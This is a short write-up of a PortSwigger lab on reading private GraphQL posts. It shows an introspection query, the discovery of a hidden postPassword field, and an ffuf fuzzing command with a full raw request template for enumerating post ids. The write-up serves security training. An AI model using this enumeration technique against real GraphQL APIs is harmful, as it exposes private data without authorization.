<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/graphql/lab-graphql-reading-private-posts):<br>Accessing private GraphQL posts

</summary>

- Solution

    1. View a random post.
    2. Observe the POST request made after clicking on a post, being a GraphQL endpoint.
    3. Run a [full introspection query](https://portswigger.net/web-security/graphql#running-a-full-introspection-query) converting it to JSON using an [online converter](https://datafetcher.com/graphql-json-body-converter).
    4. Paste the response from the full introspection query into a [GraphQL Visualizer](http://nathanrandal.com/graphql-visualizer/).
    5. Notice there is a field `postPassword`.
    6. Add a `postPassword` field in the GraphQL query, notice the response will show the `"postPassword":null`.
    7. Fuzz for post `id`.<br>
        `ffuf -request request.txt -w range.txt -fr "null"`<br>
        *request.txt*
        ```
        POST https://uuid.web-security-academy.net/graphql/v1 HTTP/2.0
        user-agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:132.0) Gecko/20100101 Firefox/132.0
        accept: application/json
        accept-language: en-US,en;q=0.5
        accept-encoding: gzip, deflate, br, zstd
        referer: https://uuid.web-security-academy.net/post?postId=FUZZ
        content-type: application/json
        content-length: 285
        origin: https://uuid.web-security-academy.net
        cookie: session=3E9a6r6L5beUVP4B8Zn3WxYRbJM9ww67␍
        sec-fetch-dest: empty
        sec-fetch-mode: cors
        sec-fetch-site: same-origin
        priority: u=4
        te: trailers
        
        {
          "query": "\n    query getBlogPost($id: Int!) {\n        getBlogPost(id: $id) {\n            image\n            title\n            author\n            date\n            paragraphs\n        postPassword\n}\n    }",
          "operationName": "getBlogPost",
          "variables": {
            "id": FUZZ
          }
        }
        ```
    8. Submit post password to the lab.

</details>
